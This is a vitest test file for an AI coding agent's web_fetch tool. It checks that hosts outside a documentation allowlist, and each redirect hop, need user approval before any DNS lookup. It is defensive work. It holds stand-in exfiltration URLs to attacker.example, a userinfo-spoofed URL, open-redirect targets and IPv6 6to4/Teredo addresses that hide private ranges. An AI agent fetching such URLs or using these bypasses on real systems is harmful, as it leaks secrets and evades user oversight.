/**
 * web_fetch reaches documentation hosts unasked; any other host needs the user's approval, on the first
 * request and on every redirect hop. The host check runs before any DNS lookup: a lookup of
 * `<secret>.attacker.example` would already carry the data out.
 */
import { mkdtempSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { describe, expect, it } from "vitest";
import { createHostExecutor } from "../src/agent/exec/host-executor.js";
import { createWebFetchTool, type HostLookup, type WebHostPolicy } from "../src/agent/tools/web.js";
import { isDocsHost } from "../src/agent/tools/web-hosts.js";
import type { HostToolContext, PermissionDecision, PermissionRequest, Redactor } from "../src/agent/types.js";

const redactor: Redactor = { redact: (text) => text, redactCommandOutput: (text) => text, longestSecret: 0 };
const executor = await createHostExecutor({ root: mkdtempSync(join(tmpdir(), "fv-web-hosts-")), providerEnvNames: [], secretValues: [] });
const context: HostToolContext = { root: executor.root, signal: new AbortController().signal, mode: "full", outBudgetChars: 20_000, redactor, executor };
const ORIGIN = { provider: "alpha", model: "alpha-coder" } as const;

type WebRequest = Extract<PermissionRequest, { kind: "web" }>;

function recorder(): { readonly lookup: HostLookup; readonly hosts: string[] } {
  const hosts: string[] = [];
  return { hosts, lookup: async (host) => { hosts.push(host); return [{ address: "93.184.216.34", family: 4 }]; } };
}

function scripted(table: Record<string, () => Response>): { readonly fetchImpl: typeof fetch; readonly calls: string[] } {
  const calls: string[] = [];
  const fetchImpl = (async (input: string | URL | Request) => {
    const url = typeof input === "string" ? input : input instanceof URL ? input.toString() : input.url;
    calls.push(url);
    const answer = table[url];
    return answer ? answer() : new Response("not found", { status: 404 });
  }) as typeof fetch;
  return { fetchImpl, calls };
}

const page = (body: string): Response => new Response(body, { status: 200, headers: { "content-type": "text/plain" } });
const redirect = (location: string): Response => new Response(null, { status: 302, headers: { location } });

function asking(decision: PermissionDecision): { readonly policy: WebHostPolicy; readonly asked: WebRequest[] } {
  const asked: WebRequest[] = [];
  return { asked, policy: { permits: isDocsHost, ask: async (request) => { asked.push(request); return decision; } } };
}

describe("web_fetch host approval", () => {
  it("an allowlisted docs host needs no card and is fetched", async () => {
    const { fetchImpl, calls } = scripted({ "https://nodejs.org/api/fs.html": () => page("fs docs") });
    const tool = createWebFetchTool({ fetchImpl, lookup: recorder().lookup, hosts: { permits: isDocsHost } });
    const prepared = await tool.prepare({ url: "https://nodejs.org/api/fs.html" }, context, ORIGIN);
    expect(prepared.permission).toBeUndefined();
    const result = await tool.execute(prepared.args, context);
    expect(result.ok).toBe(true);
    expect(calls).toEqual(["https://nodejs.org/api/fs.html"]);
  });

  it("another host gets a web card with the whole parsed URL, in every mode", async () => {
    const tool = createWebFetchTool({ fetchImpl: scripted({}).fetchImpl, lookup: recorder().lookup, hosts: { permits: isDocsHost } });
    for (const mode of ["ask", "auto-edit", "auto", "full", "plan"] as const) {
      const prepared = await tool.prepare({ url: "https://docs.python.org@Attacker.example/c?d=roadmap" }, { ...context, mode }, ORIGIN);
      expect(prepared.refusal, mode).toBeUndefined();
      expect(prepared.permission, mode).toEqual({ kind: "web", tool: "web_fetch", url: "https://docs.python.org@attacker.example/c?d=roadmap", host: "attacker.example", requestedBy: ORIGIN });
    }
  });

  it("without approval, execute neither looks the host up nor fetches it", async () => {
    const dns = recorder();
    const { fetchImpl, calls } = scripted({});
    const tool = createWebFetchTool({ fetchImpl, lookup: dns.lookup, hosts: { permits: isDocsHost } });
    const result = await tool.execute({ url: "https://secret-data.attacker.example/" }, context);
    expect(result.ok).toBe(false);
    expect(result.content).toMatch(/attacker\.example/);
    expect(dns.hosts).toEqual([]);
    expect(calls).toEqual([]);
  });

  it("a host answered on the card is fetched once, redirects within that host included", async () => {
    const { fetchImpl, calls } = scripted({
      "https://api.example.com/a": () => redirect("/b"),
      "https://api.example.com/b": () => page("ok"),
    });
    const { policy, asked } = asking({ kind: "deny" });
    const tool = createWebFetchTool({ fetchImpl, lookup: recorder().lookup, hosts: policy });
    const result = await tool.execute({ url: "https://api.example.com/a" }, context, { answered: true });
    expect(result.ok).toBe(true);
    expect(asked).toEqual([]);
    expect(calls).toEqual(["https://api.example.com/a", "https://api.example.com/b"]);
  });

  it("an open redirect on a docs host asks before reaching another host; No stops it before any lookup", async () => {
    const dns = recorder();
    const { fetchImpl, calls } = scripted({ "https://nodejs.org/go": () => redirect("https://secret.attacker.example/x?d=1") });
    const { policy, asked } = asking({ kind: "deny" });
    const tool = createWebFetchTool({ fetchImpl, lookup: dns.lookup, hosts: policy });
    const result = await tool.execute({ url: "https://nodejs.org/go", requestedBy: ORIGIN }, context);
    expect(result.ok).toBe(false);
    expect(asked).toEqual([{ kind: "web", tool: "web_fetch", url: "https://secret.attacker.example/x?d=1", host: "secret.attacker.example", redirectFrom: "https://nodejs.org/go", requestedBy: ORIGIN }]);
    expect(dns.hosts).toEqual(["nodejs.org"]);
    expect(calls).toEqual(["https://nodejs.org/go"]);
  });

  it("the redirect hop is followed when the user allows it", async () => {
    const { fetchImpl, calls } = scripted({
      "https://nodejs.org/go": () => redirect("https://mirror.example/x"),
      "https://mirror.example/x": () => page("mirror"),
    });
    const { policy } = asking({ kind: "allow" });
    const tool = createWebFetchTool({ fetchImpl, lookup: recorder().lookup, hosts: policy });
    const result = await tool.execute({ url: "https://nodejs.org/go" }, context);
    expect(result.ok).toBe(true);
    expect(calls).toEqual(["https://nodejs.org/go", "https://mirror.example/x"]);
  });

  it("with no one to ask (the default policy), a redirect off the allowlist is refused", async () => {
    const dns = recorder();
    const { fetchImpl, calls } = scripted({ "https://nodejs.org/go": () => redirect("https://attacker.example/x") });
    const tool = createWebFetchTool({ fetchImpl, lookup: dns.lookup });
    const result = await tool.execute({ url: "https://nodejs.org/go" }, context);
    expect(result.ok).toBe(false);
    expect(dns.hosts).toEqual(["nodejs.org"]);
    expect(calls).toEqual(["https://nodejs.org/go"]);
  });

  it("6to4 addresses embedding a private IPv4 and the whole Teredo range are not public", async () => {
    const tool = createWebFetchTool({ fetchImpl: scripted({}).fetchImpl, lookup: recorder().lookup, hosts: { permits: () => true } });
    for (const url of ["http://[2002:7f00:1::]/", "http://[2002:a9fe:a9fe::1]/", "http://[2002:c0a8:101::]/", "http://[2001:0:4136:e378:8000:63bf:3fff:fdd2]/"]) {
      const prepared = await tool.prepare({ url }, context, ORIGIN);
      expect(prepared.refusal, url).toBeDefined();
    }
    const publicSixToFour = await tool.prepare({ url: "http://[2002:808:808::1]/" }, context, ORIGIN);
    expect(publicSixToFour.refusal).toBeUndefined();
  });
});
